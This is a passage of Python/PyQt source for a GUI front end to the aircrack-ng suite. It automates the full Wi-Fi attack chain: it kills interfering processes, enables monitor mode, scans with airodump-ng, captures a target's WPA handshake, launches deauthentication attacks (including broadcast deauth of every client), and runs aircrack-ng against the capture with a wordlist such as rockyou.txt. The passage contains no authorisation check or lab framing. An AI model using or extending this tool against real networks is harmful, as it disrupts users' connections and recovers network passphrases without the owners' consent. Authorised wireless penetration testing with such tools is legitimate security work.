        iface_layout.addWidget(QLabel("Status:"))
        self.status_label = QLabel("⚪ Idle")
        iface_layout.addWidget(self.status_label)

        self.btn_monitor = QPushButton("▶ Start Monitor")
        self.btn_monitor.setObjectName("success")
        self.btn_monitor.clicked.connect(self.run_step_2)
        iface_layout.addWidget(self.btn_monitor)

        self.btn_monitor_stop = QPushButton("⏹ Stop Monitor")
        self.btn_monitor_stop.setObjectName("danger")
        self.btn_monitor_stop.clicked.connect(self.stop_monitor)
        self.btn_monitor_stop.setEnabled(False)
        iface_layout.addWidget(self.btn_monitor_stop)

        iface_layout.addStretch()
        iface_group.setLayout(iface_layout)
        main_layout.addWidget(iface_group)

        # ---------------- SCANNING ----------------
        steps_group = QGroupBox("Scanning")
        steps_layout = QHBoxLayout()

        self.btn1 = QPushButton("Check Kill")
        self.btn1.clicked.connect(self.run_step_1)
        steps_layout.addWidget(self.btn1)

        self.btn_scan = QPushButton("📡 Start Real-Time Scan")
        self.btn_scan.setObjectName("success")
        self.btn_scan.clicked.connect(self.run_step_3)
        steps_layout.addWidget(self.btn_scan)

        self.btn_scan_stop = QPushButton("⏹ Stop Scan")
        self.btn_scan_stop.setObjectName("danger")
        self.btn_scan_stop.clicked.connect(self.stop_realtime_scan)
        self.btn_scan_stop.setEnabled(False)
        steps_layout.addWidget(self.btn_scan_stop)

        self.btn_view_scan_csv = QPushButton("📄 View Scan CSV")
        self.btn_view_scan_csv.setObjectName("viewer")
        self.btn_view_scan_csv.clicked.connect(self.view_scan_csv)
        self.btn_view_scan_csv.setEnabled(False)
        steps_layout.addWidget(self.btn_view_scan_csv)

        self.scan_status = QLabel("⏳ Not scanning")
        steps_layout.addWidget(self.scan_status)

        steps_layout.addStretch()
        steps_group.setLayout(steps_layout)
        main_layout.addWidget(steps_group)

        # ---------------- TARGETED CAPTURE ----------------
        target_group = QGroupBox("Targeted Capture & Handshake")
        target_layout = QGridLayout()

        target_layout.addWidget(QLabel("BSSID:"), 0, 0)
        self.target_bssid = QLineEdit()
        self.target_bssid.setPlaceholderText("AA:BB:CC:DD:EE:FF")
        target_layout.addWidget(self.target_bssid, 0, 1)

        target_layout.addWidget(QLabel("Channel:"), 0, 2)
        self.target_channel = QLineEdit()
        self.target_channel.setPlaceholderText("Channel")
        target_layout.addWidget(self.target_channel, 0, 3)

        target_layout.addWidget(QLabel("File Name:"), 1, 0)
        self.capture_name = QLineEdit()
        self.capture_name.setPlaceholderText("gain")
        self.capture_name.setText("gain")
        target_layout.addWidget(self.capture_name, 1, 1)

        self.capture_location_label = QLabel("📁 Location: /tmp/handshake/")
        target_layout.addWidget(self.capture_location_label, 1, 2, 1, 2)

        target_btn_layout = QHBoxLayout()

        self.btn_target_scan = QPushButton("🎯 Start Targeted Scan")
        self.btn_target_scan.setObjectName("success")
        self.btn_target_scan.clicked.connect(self.run_targeted_scan)
        target_btn_layout.addWidget(self.btn_target_scan)

        self.btn_target_stop = QPushButton("⏹ Stop Targeted Scan")
        self.btn_target_stop.setObjectName("danger")
        self.btn_target_stop.clicked.connect(self.stop_targeted_scan)
        self.btn_target_stop.setEnabled(False)
        target_btn_layout.addWidget(self.btn_target_stop)

        target_layout.addLayout(target_btn_layout, 2, 0, 1, 4)

        view_btn_layout = QHBoxLayout()

        self.btn_view_handshake_csv = QPushButton("📄 View Handshake CSV")
        self.btn_view_handshake_csv.setObjectName("viewer")
        self.btn_view_handshake_csv.clicked.connect(self.view_handshake_csv)
        self.btn_view_handshake_csv.setEnabled(False)
        view_btn_layout.addWidget(self.btn_view_handshake_csv)

        self.btn_view_handshake_packets = QPushButton("🔍 View Handshake Results")
        self.btn_view_handshake_packets.setObjectName("viewer")
        self.btn_view_handshake_packets.clicked.connect(self.view_handshake_packets)
        self.btn_view_handshake_packets.setEnabled(False)
        view_btn_layout.addWidget(self.btn_view_handshake_packets)

        self.btn_open_wireshark = QPushButton("🔬 Open in Wireshark")
        self.btn_open_wireshark.setObjectName("wireshark")
        self.btn_open_wireshark.clicked.connect(self.open_in_wireshark)
        self.btn_open_wireshark.setEnabled(False)
        view_btn_layout.addWidget(self.btn_open_wireshark)

        target_layout.addLayout(view_btn_layout, 3, 0, 1, 4)

        self.handshake_status = QLabel("⏳ Waiting for handshake...")
        self.handshake_status.setStyleSheet("color: #8291a7;")
        target_layout.addWidget(self.handshake_status, 4, 0, 1, 4)

        target_group.setLayout(target_layout)
        main_layout.addWidget(target_group)

        # ---------------- DEAUTH ----------------
        deauth_group = QGroupBox(
            "Deauthentication Attack (for handshake capture)")
        deauth_layout = QGridLayout()

        deauth_layout.addWidget(QLabel("Target BSSID:"), 0, 0)
        self.deauth_bssid = QLineEdit()
        self.deauth_bssid.setPlaceholderText("AA:BB:CC:DD:EE:FF")
        self.deauth_bssid.editingFinished.connect(
            self._refresh_deauth_station_list)
        deauth_layout.addWidget(self.deauth_bssid, 0, 1)

        deauth_layout.addWidget(QLabel("Station MAC:"), 0, 2)
        self.deauth_station = QComboBox()
        self.deauth_station.setEditable(False)
        self.deauth_station.setMinimumWidth(240)
        self.deauth_station.setSizePolicy(QSizePolicy.Expanding, QSizePolicy.Fixed)
        self.deauth_station.addItem("FF:FF:FF:FF:FF:FF (broadcast)")
        self.deauth_station.setToolTip(
            "Select a discovered client station.\n"
            "The list is auto-populated during real-time scanning.\n"
            "Broadcast (FF:FF:FF:FF:FF:FF) deauths every client on the target.")
        deauth_layout.addWidget(self.deauth_station, 0, 3)

        deauth_layout.addWidget(QLabel("Count:"), 1, 0)
        self.deauth_count = QSpinBox()
        self.deauth_count.setRange(1, 10000)
        self.deauth_count.setValue(10)
        deauth_layout.addWidget(self.deauth_count, 1, 1)

        deauth_layout.addWidget(QLabel("Interface:"), 1, 2)
        self.deauth_iface = QLineEdit()
        self.deauth_iface.setPlaceholderText("Interface (e.g., wlan0mon)")
        deauth_layout.addWidget(self.deauth_iface, 1, 3)

        deauth_btn_layout = QHBoxLayout()

        self.btn_deauth = QPushButton("🔨 Launch Deauth Attack")
        self.btn_deauth.setObjectName("success")
        self.btn_deauth.clicked.connect(self.run_deauth_attack)
        deauth_btn_layout.addWidget(self.btn_deauth)

        self.btn_deauth_stop = QPushButton("⏹ Stop Deauth")
        self.btn_deauth_stop.setObjectName("danger")
        self.btn_deauth_stop.clicked.connect(self.stop_deauth_attack)
        self.btn_deauth_stop.setEnabled(False)
        deauth_btn_layout.addWidget(self.btn_deauth_stop)

        deauth_layout.addLayout(deauth_btn_layout, 2, 0, 1, 4)

        deauth_group.setLayout(deauth_layout)
        main_layout.addWidget(deauth_group)

        # ---------------- CRACK ----------------
        custom_group = QGroupBox("Crack Handshake  (aircrack-ng)")
        custom_layout = QGridLayout()

        custom_layout.addWidget(QLabel("Handshake File:"), 0, 0)
        self.crack_cap_combo = QComboBox()
        self.crack_cap_combo.setMinimumWidth(160)
        self.crack_cap_combo.setSizePolicy(QSizePolicy.Expanding, QSizePolicy.Fixed)
        self.crack_cap_combo.setEditable(False)
        custom_layout.addWidget(self.crack_cap_combo, 0, 1, 1, 2)

        self.crack_refresh_btn = QPushButton("🔄 Refresh")
        self.crack_refresh_btn.clicked.connect(self.refresh_crack_cap_list)
        custom_layout.addWidget(self.crack_refresh_btn, 0, 3)

        custom_layout.addWidget(QLabel("Wordlist:"), 1, 0)
        self.crack_wordlist = QLineEdit()
        self.crack_wordlist.setPlaceholderText(
            "Path to wordlist (e.g., /usr/share/wordlists/rockyou.txt)")
        custom_layout.addWidget(self.crack_wordlist, 1, 1, 1, 2)

        self.crack_browse_btn = QPushButton("📂 Browse")
        self.crack_browse_btn.clicked.connect(self.browse_wordlist)
        custom_layout.addWidget(self.crack_browse_btn, 1, 3)

        custom_btn_layout = QHBoxLayout()

        self.btn_custom = QPushButton("▶ Run aircrack-ng")
        self.btn_custom.setObjectName("success")
        self.btn_custom.clicked.connect(self.run_custom_command)
        custom_btn_layout.addWidget(self.btn_custom)

        self.btn_custom_stop = QPushButton("⏹ Stop")
        self.btn_custom_stop.setObjectName("danger")
        self.btn_custom_stop.clicked.connect(self.stop_custom_command)
        self.btn_custom_stop.setEnabled(False)
        custom_btn_layout.addWidget(self.btn_custom_stop)

        self.btn_show_crack_results = QPushButton("📊 Show Crack Results")
        self.btn_show_crack_results.setObjectName("viewer")
        self.btn_show_crack_results.clicked.connect(self.show_crack_results)
        self.btn_show_crack_results.setEnabled(True)
        custom_btn_layout.addWidget(self.btn_show_crack_results)

        custom_layout.addLayout(custom_btn_layout, 2, 0, 1, 4)

        custom_group.setLayout(custom_layout)
        main_layout.addWidget(custom_group)

        # ---------------- SELECTED NETWORK ----------------
        param_group = QGroupBox("Selected Network")
        param_layout = QGridLayout()

        param_layout.addWidget(QLabel("BSSID:"), 0, 0)
        self.bssid_input = QLineEdit()
        self.bssid_input.setPlaceholderText("AA:BB:CC:DD:EE:FF")
        param_layout.addWidget(self.bssid_input, 0, 1)

        param_layout.addWidget(QLabel("Channel:"), 0, 2)
        self.channel_input = QLineEdit()
        self.channel_input.setPlaceholderText("Channel")
        param_layout.addWidget(self.channel_input, 0, 3)

        param_layout.addWidget(QLabel("ESSID:"), 1, 0)
        self.essid_input = QLineEdit()
        self.essid_input.setReadOnly(True)
        param_layout.addWidget(self.essid_input, 1, 1)

        param_layout.addWidget(QLabel("Encryption:"), 1, 2)
        self.encryption_input = QLineEdit()
        self.encryption_input.setReadOnly(True)
        param_layout.addWidget(self.encryption_input, 1, 3)

        param_group.setLayout(param_layout)
        main_layout.addWidget(param_group)

        # ---------------- NETWORK TABLE ----------------
        table_group = QGroupBox("Networks — Live")
        table_layout = QVBoxLayout()

        self.table = QTableWidget()
        self.table.setColumnCount(9)
        self.table.setHorizontalHeaderLabels([
            "BSSID", "Channel", "ESSID", "Encryption",
            "Cipher", "Auth", "PWR", "Beacons", "Data"
        ])

        self.table.setSelectionBehavior(QTableWidget.SelectRows)
        self.table.setSelectionMode(QTableWidget.SingleSelection)
        self.table.itemClicked.connect(self.on_network_selected)
        self.table.setAlternatingRowColors(True)

        header = self.table.horizontalHeader()
        header.setSectionResizeMode(QHeaderView.Interactive)
        header.setStretchLastSection(True)

        table_layout.addWidget(self.table)
        table_group.setLayout(table_layout)
        table_group.setMinimumHeight(150)

        # ---------------- LOG ----------------
        log_group = QGroupBox("Log")
        log_layout = QVBoxLayout()

        self.log_output = QTextEdit()
        self.log_output.setReadOnly(True)
        log_layout.addWidget(self.log_output)
        log_group.setLayout(log_layout)
        log_group.setMinimumHeight(110)

        self.content_splitter = QSplitter(Qt.Vertical)
        self.content_splitter.setChildrenCollapsible(False)
        self.content_splitter.addWidget(table_group)
        self.content_splitter.addWidget(log_group)
        self.content_splitter.setStretchFactor(0, 3)
        self.content_splitter.setStretchFactor(1, 1)
        main_layout.addWidget(self.content_splitter, stretch=1)

        # ---------------- STATUS BAR ----------------
        self.statusBar = QStatusBar()
        self.setStatusBar(self.statusBar)
        self.statusBar.showMessage(f"{APP_NAME} · {APP_TAGLINE} · Ready")
        spacing_label = QLabel(" UI spacing ")
        spacing_label.setToolTip("Adjust the space between interface sections")
        self.spacing_slider = QSlider(Qt.Horizontal)
        self.spacing_slider.setRange(4, 24)
        self.spacing_slider.setValue(12)
        self.spacing_slider.setFixedWidth(115)
        self.spacing_slider.setToolTip(
            "Move left for compact spacing; right for more space")
        self.spacing_slider.valueChanged.connect(self._adjust_layout_spacing)
        self.statusBar.addPermanentWidget(spacing_label)
        self.statusBar.addPermanentWidget(self.spacing_slider)

        self.refresh_timer = QTimer()
        self.refresh_timer.timeout.connect(self.refresh_network_table)
        self.refresh_timer.setInterval(250)

        self.handshake_timer = QTimer()
        self.handshake_timer.timeout.connect(self.check_handshake)
        self.handshake_timer.setInterval(2000)

    def _adjust_layout_spacing(self, value):
        self._set_layout_spacing(self.main_content_widget, int(value))
        self.statusBar.showMessage(f"Layout spacing: {value}px", 1800)

    def _set_layout_spacing(self, widget, spacing):
        layout = widget.layout()
        if layout is not None:
            layout.setSpacing(spacing)
            for index in range(layout.count()):
                item = layout.itemAt(index)
                child_widget = item.widget()
                child_layout = item.layout()
                if child_widget is not None:
                    self._set_layout_spacing(child_widget, spacing)
                elif child_layout is not None:
                    child_layout.setSpacing(spacing)
                    for child_index in range(child_layout.count()):
                        nested = child_layout.itemAt(child_index)
                        nested_widget = nested.widget()
                        nested_layout = nested.layout()
                        if nested_widget is not None:
                            self._set_layout_spacing(nested_widget, spacing)
                        elif nested_layout is not None:
                            nested_layout.setSpacing(spacing)

    # ============================================================
    # UI CALLBACK HELPERS
    # ============================================================
    def _set_button_enabled(self, button, enabled):
        if button is not None:
            button.setEnabled(bool(enabled))

    def _append_log_from_worker(self, text):
        self._append_log(str(text))

    def _append_crack_output(self, line):
        if self.is_closing:
            return
        dlg = self._crack_dialog
        if dlg is None:
            return
        try:
            dlg.append_line(str(line))
        except RuntimeError:
            self._crack_dialog = None
        except Exception as e:
            self._append_log(f"[!] Crack viewer update error: {e}")

    def _run_ui_callback(self, callback):
        try:
            callback()
        except Exception as e:
            self._append_log(f"[!] UI update error: {e}")

    def _ui_call(self, callback):
        if QThread.currentThread() == self.thread():
            callback()
        else:
            self.worker_ui_signal.emit(callback)

    def _worker_log(self, text):
        if QThread.currentThread() == self.thread():
            self._append_log(str(text))
        else:
            self.worker_log_signal.emit(str(text))

    # ============================================================
    # LOGGING
    # ============================================================
    def log(self, text):
        if QThread.currentThread() != self.thread():
            self.worker_log_signal.emit(str(text))
            return
        self._append_log(str(text))

    def _append_log(self, text):
        if not hasattr(self, "log_output"):
            return
        timestamp = datetime.now().strftime("%H:%M:%S")
        color = "#dce7f5"
        if "[+]" in text:
            color = "#4ec9b0"
        elif "[!]" in text:
            color = "#f48771"
        elif "[*]" in text:
            color = "#67d8ee"
        elif "HANDSHAKE" in text:
            color = BTS_GOLD_BRIGHT
        elif "📁" in text:
            color = BTS_GOLD
        elif APP_NAME in text:
            color = BTS_GOLD_BRIGHT

        escaped = (str(text).replace("&", "&amp;")
                   .replace("<", "&lt;").replace(">", "&gt;"))
        self.log_output.append(
            f'<span style="color:{color};">[{timestamp}] {escaped}</span>')
        sb = self.log_output.verticalScrollBar()
        sb.setValue(sb.maximum())

    # ============================================================
    # DIALOG MANAGERS
    # ============================================================
    def _open_csv_viewer(self, csv_path):
        try:
            dlg = CsvViewerDialog(csv_path, parent=self)
            dlg.setAttribute(Qt.WA_DeleteOnClose, True)
            dlg.destroyed.connect(self._cleanup_dialogs)
            self._dialogs.append(dlg)
            dlg.show()
            self.log(f"[*] Opened CSV viewer: {csv_path}")
        except Exception as e:
            self.log(f"[!] CSV viewer error: {e}")

    def _open_handshake_viewer(self, cap_path, csv_path, bssid):
        try:
            dlg = HandshakeResultDialog(
                cap_path=cap_path, csv_path=csv_path,
                bssid=bssid, parent=self)
            dlg.setAttribute(Qt.WA_DeleteOnClose, True)
            dlg.destroyed.connect(self._cleanup_dialogs)
            self._dialogs.append(dlg)
            dlg.show()
            self.log(f"[*] Opened handshake results: {cap_path}")
        except Exception as e:
            self.log(f"[!] Handshake viewer error: {e}")

    def _cleanup_dialogs(self):
        self._dialogs = [d for d in self._dialogs if d is not None]

    # ============================================================
    # VIEW BUTTONS
    # ============================================================
    def view_scan_csv(self):
        if not self.csv_file or not Path(self.csv_file).exists():
            QMessageBox.warning(
                self, f"{APP_NAME} — No Scan CSV",
                "No scan CSV file exists yet.\n\nStart a real-time scan first.")
            return
        self._open_csv_viewer(self.csv_file)

    def view_handshake_csv(self):
        if not self.handshake_csv_file or \
                not Path(self.handshake_csv_file).exists():
            QMessageBox.warning(
                self, f"{APP_NAME} — No Handshake CSV",
                "No handshake CSV file exists yet.\n\n"
                "Start a targeted scan first.")
            return
        self._open_csv_viewer(self.handshake_csv_file)

    def view_handshake_packets(self):
        if not self.handshake_cap_file or \
                not Path(self.handshake_cap_file).exists():
            QMessageBox.warning(
                self, f"{APP_NAME} — No Handshake .cap",
                "No handshake .cap file exists yet.\n\n"
                "Start a targeted scan first.")
            return
        self._open_handshake_viewer(
            cap_path=self.handshake_cap_file,
            csv_path=self.handshake_csv_file,
            bssid=self.target_bssid.text().strip())

    def open_in_wireshark(self):
        if not self.handshake_cap_file or \
                not Path(self.handshake_cap_file).exists():
            QMessageBox.warning(
                self, f"{APP_NAME} — No Handshake .cap",
                "No handshake .cap file exists yet.\n\n"
                "Start a targeted scan first.")
            return
        try:
            subprocess.Popen(
                ["wireshark", str(self.handshake_cap_file)],
                start_new_session=True)
            self.log(f"[+] Wireshark launched on {self.handshake_cap_file}")
        except FileNotFoundError:
            QMessageBox.warning(
                self, f"{APP_NAME} — Wireshark not found",
                "Install Wireshark: sudo apt install wireshark")
        except Exception as e:
            QMessageBox.warning(
                self, f"{APP_NAME} — Error",
                f"Could not launch Wireshark:\n{e}")

    # ============================================================
    # CRACK SECTION
    # ============================================================
    def refresh_crack_cap_list(self):
        try:
            current = self.crack_cap_combo.currentText()
            self.crack_cap_combo.clear()
            base = Path("/tmp")
            cap_files = []
            for d in sorted(base.glob("handshake_*")):
                if not d.is_dir():
                    continue
                for cap in sorted(d.glob("*.cap")):
                    cap_files.append(cap)
            if not cap_files:
                self.crack_cap_combo.addItem(
                    "(no .cap files found — run Targeted Capture first)")
                self.log("[!] No .cap files found in /tmp/handshake_*/")
                return
            for cap in cap_files:
                self.crack_cap_combo.addItem(str(cap))
            if current:
                idx = self.crack_cap_combo.findText(current)
                if idx >= 0:
                    self.crack_cap_combo.setCurrentIndex(idx)
            self.log(f"[+] Found {len(cap_files)} .cap file(s) for cracking.")
        except Exception as e:
            self.log(f"[!] Refresh .cap list error: {e}")

    def browse_wordlist(self):
        try:
            path, _ = QFileDialog.getOpenFileName(
                self, "Select Wordlist", "/usr/share/wordlists",
                "Text files (*.txt *.lst *.dic);;All files (*)")
            if path:
                self.crack_wordlist.setText(path)
                self.log(f"[*] Wordlist selected: {path}")
        except Exception as e:
            self.log(f"[!] Browse wordlist error: {e}")

    def show_crack_results(self):
        try:
            if self._crack_dialog is not None:
                try:
                    if self._crack_dialog.isVisible():
                        self._crack_dialog.raise_()
                        self._crack_dialog.activateWindow()
                        return
                except Exception:
                    pass
            cap = self.crack_cap_combo.currentText().strip()
            wl = self.crack_wordlist.text().strip()
            if not cap or not Path(cap).exists():
                QMessageBox.warning(
                    self, f"{APP_NAME} — No .cap file",
                    "Please select a .cap file first.")
                return
            dlg = CrackResultDialog(
                cap_path=cap, wordlist=wl or "(not selected)", parent=self)
            dlg.setAttribute(Qt.WA_DeleteOnClose, True)
            dlg.destroyed.connect(self._on_crack_dialog_destroyed)
            self._crack_dialog = dlg
            dlg.show()
        except Exception as e:
            self.log(f"[!] Crack viewer error: {e}")

    def _on_crack_dialog_destroyed(self):
        self._crack_dialog = None

    # ============================================================
    # CRACK COMMAND
    # ============================================================
    def run_custom_command(self):
        if self.is_closing:
            return
        if self.crack_attack_running():
            self.log("[!] aircrack-ng is already running.")
            return

        cap_path = self.crack_cap_combo.currentText().strip()
        wordlist = self.crack_wordlist.text().strip()

        if not cap_path or not Path(cap_path).exists():
            self.log("[!] Please select a valid .cap file.")
            QMessageBox.warning(
                self, f"{APP_NAME} — No .cap file",
                "Please select a valid .cap file from the dropdown.\n"
                "If the list is empty, run a Targeted Capture first.")
            return

        if not wordlist or not Path(wordlist).exists():
            self.log("[!] Please select a valid wordlist file.")
            QMessageBox.warning(
                self, f"{APP_NAME} — No wordlist",
                "Please choose a wordlist file with the Browse button.")
            return

        self.log("=" * 60)
        self.log("[*] aircrack-ng command started")
        self.log(f"📁 Capture : {cap_path}")
        self.log(f"📁 Wordlist: {wordlist}")
        self.log("=" * 60)

        self.show_crack_results()
        if self._crack_dialog is None:
            self.log("[!] Crack viewer could not be opened; command not started.")
            return

        def output_sink(line):
            try:
                self.crack_output_signal.emit(str(line))
            except Exception:
                pass

        runner = CommandRunner(
            "aircrack-ng", self.log,
            output_callback=output_sink, log_to_panel=False)
        self.additional_commands.append(runner)

        cmd = ["aircrack-ng", cap_path, "-w", wordlist]

        self.btn_custom.setEnabled(False)
        self.btn_custom_stop.setEnabled(True)

        if not runner.start(cmd, None):
            if runner in self.additional_commands:
                self.additional_commands.remove(runner)
            self.btn_custom.setEnabled(True)
            self.btn_custom_stop.setEnabled(False)
            self.log("[!] aircrack-ng could not be started.")
            return

        def monitor_crack(runner_ref):
            while runner_ref.is_running() and not self.is_closing:
                time.sleep(0.25)
            if self.is_closing:
                return
            output_text = "\n".join(runner_ref.output_lines)
            if "KEY FOUND" in output_text:
                outcome = "SUCCESS — key found"
            elif "Passphrase not in dictionary" in output_text:
                outcome = "FAILED — passphrase not in wordlist"
            elif "Packets contained no EAPOL data" in output_text:
                outcome = "FAILED — no handshake in capture"
            elif "command not found" in output_text.lower():
                outcome = "FAILED — command not found"
            else:
                outcome = "finished — no success/failure marker detected"
            self._ui_call(lambda: self.btn_custom.setEnabled(True))
            self._ui_call(lambda: self.btn_custom_stop.setEnabled(False))
            if runner_ref in self.additional_commands:
                self.additional_commands.remove(runner_ref)
            self.log(f"[*] aircrack-ng {outcome}.")
            self.log("=" * 60)

        threading.Thread(
            target=monitor_crack, args=(runner,),
            name="crack-monitor", daemon=True).start()

    def crack_attack_running(self):
        return any(r.name == "aircrack-ng" and r.is_running()
                   for r in self.additional_commands)

    def stop_custom_command(self):
        if self.additional_commands:
            runner = self.additional_commands[-1]
            runner.stop()
            self.btn_custom_stop.setEnabled(False)

    # ============================================================
    # INTERFACE DETECTION
    # ============================================================
    def detect_interfaces(self):
        try:
            self.log("[*] Detecting wireless interfaces...")
            self.iface_combo.clear()
            interfaces = []
            try:
                result = subprocess.run(
                    ["iwconfig"], capture_output=True, text=True,
                    timeout=10, start_new_session=True)
            except Exception as e:
                self.log(f"[!] iwconfig error: {e}")
                return
            for line in result.stdout.splitlines():
                if "IEEE 802.11" in line:
                    parts = line.split()
                    if parts:
                        iface = parts[0].rstrip(":")
                        if iface not in interfaces:
                            interfaces.append(iface)
            if interfaces:
                self.iface_combo.addItems(interfaces)
                self.log(f"[+] Found: {', '.join(interfaces)}")
                self.statusBar.showMessage(
                    f"Found {len(interfaces)} wireless interface(s)")
            else:
                self.log("[!] No wireless interfaces found.")
        except Exception as e:
            self.log(f"[!] Interface detection error: {e}")

    # ============================================================
    # STEP 1 — CHECK KILL
    # ============================================================
    def run_step_1(self):
        if self.is_closing:
            return
        self.log("=" * 60)
        self.log("[*] Running airmon-ng check kill...")
        self.log("=" * 60)
        self.worker_button_signal.emit(self.btn1, False)

        def worker():
            proc = None
            try:
                try:
                    proc = subprocess.Popen(
                        ["sudo", "airmon-ng", "check", "kill"],
                        stdout=subprocess.DEVNULL,
                        stderr=subprocess.DEVNULL,
                        text=True, env=os.environ.copy(),
                        start_new_session=True)
                except TypeError:
                    proc = subprocess.Popen(
                        ["sudo", "airmon-ng", "check", "kill"],
                        stdout=subprocess.DEVNULL,
                        stderr=subprocess.DEVNULL,
                        text=True, env=os.environ.copy())
                proc.wait(timeout=30)
                if proc.returncode == 0:
                    self._worker_log(
                        "[+] check kill completed successfully.")
                else:
                    self._worker_log(
                        f"[!] check kill returned exit code {proc.returncode}")
            except subprocess.TimeoutExpired:
                self._worker_log("[!] check kill timed out.")
                if proc is not None:
                    try:
                        proc.terminate()
                        proc.wait(timeout=3)
                    except Exception:
                        try:
                            proc.kill()
                        except Exception:
                            pass
            except Exception as e:
                self._worker_log(f"[!] Step 1 error: {e}")
            finally:
                self.worker_button_signal.emit(self.btn1, True)
                self._worker_log("[*] Check kill operation finished.")

        threading.Thread(target=worker, daemon=True).start()

    # ============================================================
    # STEP 2 — START MONITOR
    # ============================================================
    def run_step_2(self):
        if self.is_closing:
            return
        iface = self.iface_combo.currentText().strip()
        if not iface:
            self.log("[!] No wireless interface selected.")
            return
        self.log("=" * 60)
        self.log(f"[*] Starting monitor mode on {iface}...")
        self.log("=" * 60)
        self.btn_monitor.setEnabled(False)
        self.btn_monitor_stop.setEnabled(True)

        def worker():
            try:
                result = subprocess.run(
                    ["sudo", "airmon-ng", "start", iface],
                    capture_output=True, text=True,
                    timeout=30, start_new_session=True)
                output = result.stdout + "\n" + result.stderr
                monitor = self.find_monitor_interface(iface, output)
                if monitor:
                    self.monitor_interface = monitor
                    self.log(f"[+] Monitor interface created: {monitor}")
                    self._ui_call(
                        lambda: self.status_label.setText("🟢 Monitor active"))
                    self._ui_call(
                        lambda: self.status_label.setStyleSheet(
                            "color: #4ec9b0;"))
                    self._ui_call(
                        lambda: self.statusBar.showMessage(
                            f"Monitor interface: {monitor}"))
                    self._ui_call(
                        lambda: self.deauth_iface.setText(monitor))
                else:
                    self.log(
                        "[!] Could not determine monitor interface automatically.")
                    self._ui_call(
                        lambda: self.btn_monitor_stop.setEnabled(False))
            except Exception as e:
                self.log(f"[!] Monitor-mode error: {e}")
                self._ui_call(lambda: self.btn_monitor_stop.setEnabled(False))
            finally:
                self._ui_call(lambda: self.btn_monitor.setEnabled(True))

        threading.Thread(target=worker, daemon=True).start()

    # ============================================================
    # STOP MONITOR
    # ============================================================
    def stop_monitor(self):
        if self.is_closing:
            return
        iface = self.monitor_interface or self.iface_combo.currentText().strip()
        if not iface:
            self.log("[!] No monitor interface to stop.")
            return
        self.log(f"[*] Stopping monitor mode on {iface}...")
        self.btn_monitor_stop.setEnabled(False)

        def worker():
            try:
                subprocess.run(
                    ["sudo", "airmon-ng", "stop", iface],
                    capture_output=True, text=True,
                    timeout=30, start_new_session=True)
                self._worker_log(f"[+] airmon-ng stop {iface} done.")
            except Exception as e:
                self._worker_log(f"[!] Stop monitor error: {e}")
            finally:
                self.monitor_interface = None
                self._ui_call(
                    lambda: self.status_label.setText("⚪ Idle"))
                self._ui_call(
                    lambda: self.status_label.setStyleSheet(""))
                self._ui_call(lambda: self.btn_monitor.setEnabled(True))
                self._ui_call(
                    lambda: self.btn_monitor_stop.setEnabled(False))

        threading.Thread(target=worker, daemon=True).start()

    # ============================================================
    # FIND MONITOR INTERFACE
    # ============================================================
    def find_monitor_interface(self, original, output):
        possible = [f"{original}mon"]
        for line in output.splitlines():
            if "monitor mode" in line.lower():
                words = line.replace("(", " ").replace(")", " ").split()
                for word in words:
                    if word.endswith("mon") and len(word) > 3:
                        possible.insert(0, word)
        for candidate in possible:
            try:
                result = subprocess.run(
                    ["iw", "dev", candidate, "info"],
                    capture_output=True, text=True,
                    timeout=5, start_new_session=True)
                if result.returncode == 0:
                    return candidate
            except Exception:
                pass
        return None

    # ============================================================
    # STEP 3 — REAL-TIME SCAN
    # ============================================================
    def run_step_3(self):
        if self.is_closing:
            return
        if self.realtime_scan.is_running():
            self.log("[!] Real-time scan is already running.")
            return
        iface = self.monitor_interface or self.iface_combo.currentText().strip()
        if not iface:
            self.log("[!] No interface available.")
            return
        self.log("=" * 60)
        self.log(f"[*] Starting real-time scan on {iface}...")

        self.table.setRowCount(0)
        self.networks.clear()
        self._known_stations.clear()
        self._refresh_deauth_station_list()

        self.btn_scan.setEnabled(False)
        self.btn_scan_stop.setEnabled(True)
        self.scan_status.setText("🔄 Scanning...")
        self.scan_status.setStyleSheet("color: #67d8ee;")

        timestamp = int(time.time())
        scan_dir = Path("/tmp") / f"wifi_gui_{timestamp}"
        scan_dir.mkdir(parents=True, exist_ok=True)
        self.csv_prefix = str(scan_dir / "scan")
        self.csv_file = Path(self.csv_prefix + "-01.csv")

        self.log(f"📁 Output directory: {scan_dir}")
        self.log(f"📁 CSV file:         {self.csv_file}")
        self.log("=" * 60)

        self._ui_call(lambda: self.btn_view_scan_csv.setEnabled(True))
        self.capture_location_label.setText(f"📁 Location: {scan_dir}/")

        cmd = [
            "sudo", "airodump-ng",
            "--output-format", "csv",
            "--write", self.csv_prefix,
            iface,
        ]

        success = self.realtime_scan.start(cmd)
        if success:
            self.refresh_timer.start()

        def monitor_scan():
            while self.realtime_scan.is_running() and not self.is_closing:
                time.sleep(0.5)
            if not self.is_closing:
                self._ui_call(lambda: self.btn_scan.setEnabled(True))
                self._ui_call(lambda: self.btn_scan_stop.setEnabled(False))
                self._ui_call(
                    lambda: self.scan_status.setText("⏹ Scan stopped"))
                self._ui_call(
                    lambda: self.scan_status.setStyleSheet("color: #8291a7;"))
                self._ui_call(
                    lambda: self.statusBar.showMessage("Scan stopped"))
                self._ui_call(self.refresh_timer.stop)
                self.log("[*] Real-time scan stopped.")

        threading.Thread(target=monitor_scan, daemon=True).start()

    def stop_realtime_scan(self):
        self.realtime_scan.stop()
        self.btn_scan_stop.setEnabled(False)

    # ============================================================
    # TARGETED CAPTURE
    # ============================================================
    def run_targeted_scan(self):
        if self.is_closing:
            return
        if self.targeted_scan.is_running():
            self.log("[!] Targeted scan is already running.")
            return
        bssid = self.target_bssid.text().strip()
        channel = self.target_channel.text().strip()
        capture_name = self.capture_name.text().strip()

        if not bssid:
            self.log("[!] Please enter a BSSID.")
            return
        if not channel:
            self.log("[!] Please enter a channel.")
            return
        if not capture_name:
            self.log("[!] Please enter a file name (e.g., gain).")
            return

        iface = self.monitor_interface or self.iface_combo.currentText().strip()
        if not iface:
            self.log("[!] No interface available.")
            return

        timestamp = int(time.time())
        self.handshake_dir = Path("/tmp") / f"handshake_{timestamp}"
        self.handshake_dir.mkdir(parents=True, exist_ok=True)
        self.handshake_prefix = str(self.handshake_dir / capture_name)
        self.handshake_cap_file = Path(self.handshake_prefix + "-01.cap")
        self.handshake_csv_file = Path(self.handshake_prefix + "-01.csv")

        self.capture_location_label.setText(
            f"📁 Location: {self.handshake_dir}/")
        self.handshake_status.setText(
            "⏳ Capturing... Waiting for handshake...")
        self.handshake_status.setStyleSheet("color: #f0c674;")

        self.log("=" * 60)
